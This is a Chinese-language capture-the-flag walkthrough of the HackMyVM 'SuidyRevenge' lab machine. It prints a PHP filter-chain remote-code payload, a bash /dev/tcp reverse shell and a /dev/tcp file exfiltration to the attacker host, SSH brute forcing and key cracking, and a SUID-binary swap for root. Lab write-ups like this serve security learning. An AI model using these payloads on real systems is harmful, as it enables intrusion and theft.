---
date: 2024-12-15T11:45:51+08:00
title : 'HackMyVM-SuidyRevenge'
categories:
  - Target Machine
tags:
  - hackmyvm
---

前面的方向是错的，如果只想看正确的方案请看后面

```text
$ nmap -sS -sVC -O -p 22,80 192.168.31.7 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 99:04:21:6d:81:68:2e:d7:fe:5e:b2:2c:1c:a2:f5:3d (RSA)
|   256 b2:4e:c2:91:2a:ba:eb:9c:b7:26:69:08:a2:de:f2:f1 (ECDSA)
|_  256 66:4e:78:52:b1:2d:b6:9a:8b:56:2b:ca:e5:48:55:2d (ED25519)
80/tcp open  http    nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:71:5C:2A (Oracle VirtualBox virtual NIC)

$ nmap -sU --top-ports 25 192.168.31.7 -sV -o nmapscan/nmap_udp
PORT      STATE         SERVICE      VERSION
53/udp    open|filtered domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
111/udp   closed        rpcbind
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   closed        netbios-ns
138/udp   closed        netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   open|filtered microsoft-ds
500/udp   open|filtered isakmp
514/udp   open|filtered syslog
520/udp   closed        route
631/udp   closed        ipp
998/udp   open|filtered puparp
1434/udp  open|filtered ms-sql-m
1701/udp  open|filtered L2TP
1900/udp  open|filtered upnp
4500/udp  open|filtered nat-t-ike
5353/udp  closed        zeroconf
49152/udp closed        unknown
49154/udp closed        unknown
MAC Address: 08:00:27:71:5C:2A (Oracle VirtualBox virtual NIC)

$ curl -I http://192.168.31.7/
HTTP/1.1 200 OK
Server: nginx/1.14.2
Date: Sun, 15 Dec 2024 03:47:48 GMT
Content-Type: text/html
Content-Length: 322
Last-Modified: Thu, 01 Oct 2020 18:11:16 GMT
Connection: keep-alive
ETag: "5f761bc4-142"
Accept-Ranges: bytes

$ curl http://192.168.31.7/
Im proud to announce that "theuser" is not anymore in our servers.
Our admin "mudra" is the best admin of the world.
-suidy

<!--

"mudra" is not the best admin, IM IN!!!!
He only changed my password to a different but I had time
to put 2 backdoors (.php) from my KALI into /supersecure to keep the access!

-theuser

-->

$ gobuster dir -u http://192.168.31.7/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -x html,php,txt,zip
/index.html           (Status: 200) [Size: 322]

$ gobuster dir -u http://192.168.31.7/supersecure -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -x html,php,txt,zip
<empty>

$ gobuster dir -u http://192.168.31.7/supersecure -w /usr/share/wordlists/seclists/Discovery/Web-Content/CommonBackdoors-PHP.fuzz.txt
/simple-backdoor.php  (Status: 200) [Size: 28]

$ curl http://192.168.31.7/supersecure/simple-backdoor.php
cmd parameter is my friend.

$ curl http://192.168.31.7/supersecure/simple-backdoor.php?cmd=ls
cmd parameter is my friend.
<pre>mysuperbackdoor.php
simple-backdoor.php
</pre>
```

在浏览器里使用 ls -la 并没有自动编码，我们可能要寻找一下正常编码的形式

```text
$ curl http://192.168.31.7/supersecure/mysuperbackdoor.php?file=/etc/passwd
file parameter is my friend.
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
murda:x:1000:1000:murda,,,:/home/murda:/bin/bash
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
violent:x:1001:1001:,,,:/home/violent:/bin/bash
yo:x:1002:1002:,,,:/home/yo:/bin/bash
ruin:x:1003:1003:,,,:/home/ruin:/bin/bash
theuser:x:1004:1004:,,,:/home/theuser:/bin/bash
suidy:x:1005:1005:,,,:/home/suidy:/bin/bash
```

考虑php://filter的反弹shell，因为另一个后门的编码形式我们并不知道

```text
$ curl http://192.168.31.7/supersecure/mysuperbackdoor.php?file=php://filter/read=convert.base64-encode/resource=simple-backdoor.php
file parameter is my friend.
Y21kIHBhcmFtZXRlciBpcyBteSBmcmllbmQuCjw/cGhwCgppZihpc3NldCgkX1JFUVVFU1RbJ2NtZCddKSl7CiAgICAgICAgZWNobyAiPHByZT4iOwogICAgICAgICRjbWQgPSAoJF9SRVFVRVNUWydjbWQnXSk7CiAgICAgICAgJHJlc3VsdCA9IHByZWdfcmVwbGFjZSgiL1teYS16QS1aMC05XSsvIiwgIiIsICRjbWQpOwogICAgICAgIHN5c3RlbSgkcmVzdWx0KTsKICAgICAgICBlY2hvICI8L3ByZT4iOwogICAgICAgIGRpZTsKfQoKPz4K

$ echo "Y21kIHBhcmFtZXRlciBpcyBteSBmcmllbmQuCjw/cGhwCgppZihpc3NldCgkX1JFUVVFU1RbJ2NtZCddKSl7CiAgICAgICAgZWNobyAiPHByZT4iOwogICAgICAgICRjbWQgPSAoJF9SRVFVRVNUWydjbWQnXSk7CiAgICAgICAgJHJlc3VsdCA9IHByZWdfcmVwbGFjZSgiL1teYS16QS1aMC05XSsvIiwgIiIsICRjbWQpOwogICAgICAgIHN5c3RlbSgkcmVzdWx0KTsKICAgICAgICBlY2hvICI8L3ByZT4iOwogICAgICAgIGRpZTsKfQoKPz4K" | base64 -d
cmd parameter is my friend.
<?php

if(isset($_REQUEST['cmd'])){
        echo "<pre>";
        $cmd = ($_REQUEST['cmd']);
        $result = preg_replace("/[^a-zA-Z0-9]+/", "", $cmd);
        system($result);
        echo "</pre>";
        die;
}

?>
```

浏览器访问：

```text
http://192.168.31.7/supersecure/mysuperbackdoor.php?file=php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16|convert.iconv.WINDOWS-1258.UTF32LE|convert.iconv.ISIRI3342.ISO-IR-157|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.BIG5.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.iconv.ISO-IR-103.850|convert.iconv.PT154.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.SJIS|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.ISO88594.UTF16|convert.iconv.IBM5347.UCS4|convert.iconv.UTF32BE.MS936|convert.iconv.OSF00010004.T.61|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-2.OSF00030010|convert.iconv.CSIBM1008.UTF32BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.iconv.CP950.UTF16|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.8859_3.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.864.UTF32|convert.iconv.IBM912.NAPLPS|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.ISO6937.8859_4|convert.iconv.IBM868.UTF-16LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L4.UTF32|convert.iconv.CP1250.UCS-2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.855.CP936|convert.iconv.IBM-932.UTF-8|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.8859_3.UTF16|convert.iconv.863.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF16|convert.iconv.ISO6937.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF32|convert.iconv.L6.UCS-2|convert.iconv.UTF-16LE.T.61-8BIT|convert.iconv.865.UCS-4LE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CSIBM1161.UNICODE|convert.iconv.ISO-IR-156.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp&cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.31.240%2F1234%200%3E%261%22

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.7] 34288
bash: cannot set terminal process group (347): Inappropriate ioctl for device
bash: no job control in this shell
www-data@MiWiFi-RD04-srv:~/html/supersecure$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@MiWiFi-RD04-srv:~/html$ cat murdanote.txt
I always lost my password so Im using
one password from rockyou.txt !

-murda

www-data@MiWiFi-RD04-srv:~/html$ ls -la /home
total 32
drwxr-xr-x  8 root    root    4096 Oct  1  2020 .
drwxr-xr-x 18 root    root    4096 Oct  1  2020 ..
drwxrwxr--  3 murda   murda   4096 Oct  1  2020 murda
drwxrwx---  2 ruin    ruin    4096 Oct  1  2020 ruin
drwxrwxr-x  3 suidy   suidy   4096 Oct  2  2020 suidy
drwxrwx---  3 theuser theuser 4096 Oct  2  2020 theuser
drwxrwx---  3 violent violent 4096 Oct  1  2020 violent
drwxrwx---  2 yo      yo      4096 Oct  1  2020 yo

$ hydra -l murda -P /usr/share/wordlists/rockyou.txt ssh://192.168.31.7:22 -V -I
[22][ssh] host: 192.168.31.7   login: murda   password: iloveyou


$ ssh murda@192.168.31.7
murda@MiWiFi-RD04-srv:~$ id
uid=1000(murda) gid=1000(murda) groups=1000(murda),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev)

murda@MiWiFi-RD04-srv:~$ cat secret.txt
I know that theuser is here!
I just got the id_rsa from "violent".
I will put the key in a secure place for theuser!
I hope he find it.
Remember that rockyou.txt is your friend!

murda@MiWiFi-RD04-srv:/home$ find / -name id_rsa 2>/dev/null
/usr/games/id_rsa

murda@MiWiFi-RD04-srv:/usr/games$ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABDGbexiJO
b7KaTASSyt9yKFAAAAEAAAAAEAAAEXAAAAB3NzaC1yc2EAAAADAQABAAABAQC/9FkJSQol
...
ORebGQ41OO++boyqMUAeWPCp0U16acJ7l/copQQcuIZ0mTched3eyetddQ5FMCHv2EbvK5
ovZ9EUC8ryJgnq1/+ECUOutT5q49Q=
-----END OPENSSH PRIVATE KEY-----

$ vim violent_id_rsa
$ chmod 600 violent_id_rsa
$ ssh2john violent_id_rsa > hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
ihateu           (violent_id_rsa)

$ ssh -i violent_id_rsa violent@192.168.31.7
Enter passphrase for key 'violent_id_rsa':
violent@MiWiFi-RD04-srv:~$ id
uid=1001(violent) gid=1001(violent) groups=1001(violent)

violent@MiWiFi-RD04-srv:~$ sudo -l
Matching Defaults entries for violent on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User violent may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/violent

violent@MiWiFi-RD04-srv:~$ ./pspy64
2024/12/15 00:41:14 CMD: UID=0     PID=1      | /sbin/init
2024/12/15 00:42:01 CMD: UID=0     PID=1779   | /usr/sbin/CRON -f
2024/12/15 00:42:01 CMD: UID=0     PID=1780   | /usr/sbin/CRON -f
2024/12/15 00:42:01 CMD: UID=0     PID=1781   | /bin/sh -c sh /root/script.sh
2024/12/15 00:42:01 CMD: UID=0     PID=1782   | sh /root/script.sh
2024/12/15 00:42:01 CMD: UID=0     PID=1783   | sh /root/script.sh
2024/12/15 00:42:01 CMD: UID=0     PID=1784   | sh /root/script.sh

violent@MiWiFi-RD04-srv:~$ ls -la /usr/bin/violent
-rwsr-sr-x 1 root violent 16608 Oct  1  2020 /usr/bin/violent

$ nc -lvnp 6666 > violent
violent@MiWiFi-RD04-srv:~$ cat /usr/bin/violent > /dev/tcp/192.168.31.240/6666
```

至此，此路不通！

在根据网上相应的wp指导后，我终于找到了突破点

```text
$ curl http://192.168.31.7/
Im proud to announce that "theuser" is not anymore in our servers.
Our admin "mudra" is the best admin of the world.
-suidy

<!--

"mudra" is not the best admin, IM IN!!!!
He only changed my password to a different but I had time
to put 2 backdoors (.php) from my KALI into /supersecure to keep the access!

-theuser

-->
```

suidy靶机的关键用户是theuser，这里它的密码就是different

```text
$ ssh theuser@192.168.31.7
theuser@192.168.31.7's password:

theuser@suidyrevenge:~$ id
uid=1004(theuser) gid=1004(theuser) groups=1004(theuser)

theuser@suidyrevenge:~$ cat user.txt

                                   .     **
                                *           *.
                                              ,*
                                                 *,
                         ,                         ,*
                      .,                              *,
                    /                                    *
                 ,*                                        *,
               /.                                            .*.
             *                                                  **
             ,*                                               ,*
                **                                          *.
                   **                                    **.
                     ,*                                **
                        *,                          ,*
                           *                      **
                             *,                .*
                                *.           **
                                  **      ,*,
                                     ** *,



HMVbisoususeryay

theuser@suidyrevenge:/home/suidy$ ./suidyyyyy

suidy@suidyrevenge:/home/suidy$ id
uid=1005(suidy) gid=1004(theuser) groups=1004(theuser)

suidy@suidyrevenge:/home/suidy$ cat note.txt
I know that theuser is not here anymore but suidyyyyy is now more secure!
root runs the script as in the past that always gives SUID to suidyyyyy binary
but this time also check the size of the file.
WE DONT WANT MORE "theuser" HERE!.
WE ARE SECURE NOW.

-suidy
```

我在这里使用ssh-keygen建立了suidy的公私钥方便我们后续操作

```text
suidy@suidyrevenge:/home/suidy$ ssh-keygen

suidy@suidyrevenge:/home/suidy$ mv .ssh/id_rsa.pub .ssh/authorized_keys
suidy@suidyrevenge:/home/suidy$ cat .ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
...
CS7R0D15/GL6aCD1AAAAEnN1aWR5QHN1aWR5cmV2ZW5nZQ==
-----END OPENSSH PRIVATE KEY-----

theuser@suidyrevenge:/home/suidy$ ls -liah
total 56K
267582 drwxrwxr-x 4 suidy suidy   4.0K Dec 15 05:50 .
262150 drwxr-xr-x 8 root  root    4.0K Oct  1  2020 ..
267604 -rw------- 1 suidy suidy     25 Oct  1  2020 .bash_history
267584 -rwxrwx--- 1 suidy suidy    220 Oct  1  2020 .bash_logout
267583 -rwxrwx--- 1 suidy suidy   3.5K Oct  1  2020 .bashrc
267597 drwxr-xr-x 3 suidy suidy   4.0K Oct  1  2020 .local
267606 -rw-r----- 1 suidy suidy    262 Oct  1  2020 note.txt
267585 -rwxrwx--- 1 suidy suidy    807 Oct  1  2020 .profile
267623 drwx------ 2 suidy theuser 4.0K Dec 15 05:50 .ssh
267621 -rwsrws--- 1 root  theuser  17K Oct  2  2020 suidyyyyy
```

结合上一个靶机的内容，我们可以知道这个应该还是会自动加上suid的执行权限

这次要保证写入程序的字节数相等

那么我们先写一个 getshell.c

```text
suidy@suidyrevenge:~$ vi getshell.c
suidy@suidyrevenge:~$ cat getshell.c
#include <unistd.h>
#include <stdio.h>
int main (void)
{
    setgid(0);
    setuid(0);
    system("/bin/bash");
    return 0;
}

suidy@suidyrevenge:~$ ls -la
total 80
drwxrwxr-x 4 suidy suidy    4096 Dec 15 06:12 .
drwxr-xr-x 8 root  root     4096 Oct  1  2020 ..
-rwxr-xr-x 1 suidy suidy   16712 Dec 15 06:12 a.out
-rw------- 1 suidy suidy      25 Oct  1  2020 .bash_history
-rwxrwx--- 1 suidy suidy     220 Oct  1  2020 .bash_logout
-rwxrwx--- 1 suidy suidy    3526 Oct  1  2020 .bashrc
-rw-r--r-- 1 suidy suidy     131 Dec 15 06:12 getshell.c
drwxr-xr-x 3 suidy suidy    4096 Oct  1  2020 .local
-rw-r----- 1 suidy suidy     262 Oct  1  2020 note.txt
-rwxrwx--- 1 suidy suidy     807 Oct  1  2020 .profile
drwx------ 2 suidy theuser  4096 Dec 15 05:50 .ssh
-rwsrws--- 1 root  theuser 16712 Oct  2  2020 suidyyyyy
```

可以看到正好相等

```text
suidy@suidyrevenge:~$ chmod 777 a.out
theuser@suidyrevenge:/home/suidy$ cp a.out suidyyyyy
theuser@suidyrevenge:/home/suidy$ ls -la
total 80
drwxrwxr-x 4 suidy suidy    4096 Dec 15 06:15 .
drwxr-xr-x 8 root  root     4096 Oct  1  2020 ..
-rwxrwxrwx 1 suidy suidy   16712 Dec 15 06:12 a.out
-rw------- 1 suidy suidy      36 Dec 15 06:14 .bash_history
-rwxrwx--- 1 suidy suidy     220 Oct  1  2020 .bash_logout
-rwxrwx--- 1 suidy suidy    3526 Oct  1  2020 .bashrc
-rw-r--r-- 1 suidy suidy     131 Dec 15 06:12 getshell.c
drwxr-xr-x 3 suidy suidy    4096 Oct  1  2020 .local
-rw-r----- 1 suidy suidy     262 Oct  1  2020 note.txt
-rwxrwx--- 1 suidy suidy     807 Oct  1  2020 .profile
drwx------ 2 suidy theuser  4096 Dec 15 05:50 .ssh
-rwsrws--- 1 root  theuser 16712 Dec 15 06:16 suidyyyyy
theuser@suidyrevenge:/home/suidy$ ./suidyyyyy

root@suidyrevenge:/home/suidy# id
uid=0(root) gid=0(root) groups=0(root),1004(theuser)
root@suidyrevenge:/root# cat root.txt

                                   .     **
                                *           *.
                                              ,*
                                                 *,
                         ,                         ,*
                      .,                              *,
                    /                                    *
                 ,*                                        *,
               /.                                            .*.
             *                                                  **
             ,*                                               ,*
                **                                          *.
                   **                                    **.
                     ,*                                **
                        *,                          ,*
                           *                      **
                             *,                .*
                                *.           **
                                  **      ,*,
                                     ** *,


HMVvoilarootlala
```

这里还有另一种解法：

我们来分析一下脚本：

```text
root@suidyrevenge:/root# cat script.sh
FILE=/home/suidy/suidyyyyy
if [ -f "$FILE" ]; then
echo ""
        else
   cp /root/suidyyyyy /home/suidy
   chown root:theuser /home/suidy/suidyyyyy
   chmod 770 /home/suidy/suidyyyyy
   chmod +s /home/suidy/suidyyyyy

fi


if [ $(stat -c%s /root/suidyyyyy) -ne $(stat -c%s /home/suidy/suidyyyyy) ]; then
   echo "They're different."
   cp /root/suidyyyyy /home/suidy
   chown root:theuser /home/suidy/suidyyyyy
   chmod 770 /home/suidy/suidyyyyy
   chmod +s /home/suidy/suidyyyyy
else
chmod
```

我们做一个实验

```text
root@D1ngT0m-CloudServer:~# cat 1.sh; chmod +x 1.sh
cp /root/getshell /home/us3R
chmod +s /home/us3R/getshell

us3R@D1ngT0m-CloudServer:~$ cat a.c
int main(void){
        setuid(0);
        setgid(0);
        system("/bin/bash");
}
us3R@D1ngT0m-CloudServer:~$ gcc a.c -o getshell
us3R@D1ngT0m-CloudServer:~$ ./getshell

root@D1ngT0m-CloudServer:~# ./1.sh
cp: cannot create regular file '/home/us3R/getshell': Text file busy
```

我们退出getshell的进程

然后

```text
us3R@D1ngT0m-CloudServer:~$ echo '/bin/bash' > getshell; chmod +x getshell
us3R@D1ngT0m-CloudServer:~$ ./getshell

root@D1ngT0m-CloudServer:~# ./1.sh

us3R@D1ngT0m-CloudServer:~$ cat getshell
echo "1"
```

二进制文件： 当执行一个二进制可执行文件时，操作系统会将该文件的内容加载到内存中，并为其创建一个独立的进程。在加载过程中，操作系统可能会对该文件进行锁定，以确保文件内容在执行期间不被修改或替换。这就是为什么在运行 getshell 时，尝试复制和覆盖 getshell 文件会出现 Text file busy 错误的原因，因为文件正在被执行，系统阻止了对其的修改。

脚本文件： 脚本文件（如 Shell 脚本）在执行时并不会被操作系统锁定。相反，Shell 解释器会读取脚本文件的内容并逐行解释执行。因此，即使脚本正在执行，文件本身仍然可以被修

改或替换。这解释了在将 getshell 替换为脚本后，1.sh 能够成功复制并修改 getshell 文件。脚本文件只是文本文件，由解释器（如 Bash）按需读取和执行。由于不需要一次性将整个文件加载到内存中，操作系统对其的管理较为宽松，允许在执行期间对文件进行修改。

所以我们有另一种提权方案

```text
root@suidyrevenge:/home/suidy# cat /root/script.sh
FILE=/home/suidy/suidyyyyy
if [ -f "$FILE" ]; then
echo ""
        else
   cp /root/suidyyyyy /home/suidy
   chown root:theuser /home/suidy/suidyyyyy
   chmod 770 /home/suidy/suidyyyyy
   chmod +s /home/suidy/suidyyyyy

fi


if [ $(stat -c%s /root/suidyyyyy) -ne $(stat -c%s /home/suidy/suidyyyyy) ]; then
   echo "They're different."
   cp /root/suidyyyyy /home/suidy
   echo $? > /tmp/v.log
   chown root:theuser /home/suidy/suidyyyyy
   chmod 770 /home/suidy/suidyyyyy
   chmod +s /home/suidy/suidyyyyy
else
chmod +s /home/suidy/suidyyyyy
fi

theuser@suidyrevenge:/home/suidy$ cat getshell.c

int a = 1;
int b = 2;
int main(void)
{
    setgid(0);
    setuid(0);
    system("/bin/bash");
    return 0;
}
theuser@suidyrevenge:/home/suidy$ gcc getshell.c
theuser@suidyrevenge:/home/suidy$ cat a.out > suidyyyyy
theuser@suidyrevenge:/home/suidy$ ls -la
total 84
drwxrwxr-x 4 suidy suidy    4096 Dec 15 10:25 .
drwxr-xr-x 8 root  root     4096 Oct  1  2020 ..
-rw-r--r-- 1 root  root       54 Dec 15 10:26 a.log
-rwxr-xr-x 1 root  root    16776 Dec 15 10:02 a.out
-rw------- 1 suidy suidy     476 Dec 15 10:17 .bash_history
-rwxrwx--- 1 suidy suidy     220 Oct  1  2020 .bash_logout
-rwxrwx--- 1 suidy suidy    3526 Oct  1  2020 .bashrc
-rw-r--r-- 1 suidy suidy     114 Dec 15 10:02 getshell.c
drwxr-xr-x 3 suidy suidy    4096 Oct  1  2020 .local
-rw-r----- 1 suidy suidy     262 Oct  1  2020 note.txt
-rwxrwx--- 1 suidy suidy     807 Oct  1  2020 .profile
drwx------ 2 suidy theuser  4096 Dec 15 05:50 .ssh
-rwxrwx--- 1 root  theuser 16776 Dec 16 06:39 suidyyyyy
```

我们等待一下

```text
theuser@suidyrevenge:/home/suidy$ ls -la
total 84
drwxrwxr-x 4 suidy suidy    4096 Dec 15 10:25 .
drwxr-xr-x 8 root  root     4096 Oct  1  2020 ..
-rw-r--r-- 1 root  root       54 Dec 15 10:26 a.log
-rwxr-xr-x 1 root  root    16776 Dec 15 10:02 a.out
-rw------- 1 suidy suidy     476 Dec 15 10:17 .bash_history
-rwxrwx--- 1 suidy suidy     220 Oct  1  2020 .bash_logout
-rwxrwx--- 1 suidy suidy    3526 Oct  1  2020 .bashrc
-rw-r--r-- 1 suidy suidy     114 Dec 15 10:02 getshell.c
drwxr-xr-x 3 suidy suidy    4096 Oct  1  2020 .local
-rw-r----- 1 suidy suidy     262 Oct  1  2020 note.txt
-rwxrwx--- 1 suidy suidy     807 Oct  1  2020 .profile
drwx------ 2 suidy theuser  4096 Dec 15 05:50 .ssh
-rwsrws--- 1 root  theuser 16776 Dec 16 06:39 suidyyyyy
theuser@suidyrevenge:/home/suidy$ ./suidyyyyy
root@suidyrevenge:/home/suidy# id
uid=0(root) gid=0(root) groups=0(root),1004(theuser)

root@suidyrevenge:/home/suidy# cat /tmp/v.log
1
```

原页链接（显示文字与地址不同）

```text
http://192.168.31.7/supersecure%20-w%20/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt
http://192.168.31.7/supersecure%20-w%20/usr/share/wordlists/seclists/Discovery/Web-Content/CommonBackdoors-PHP.fuzz.txt
```
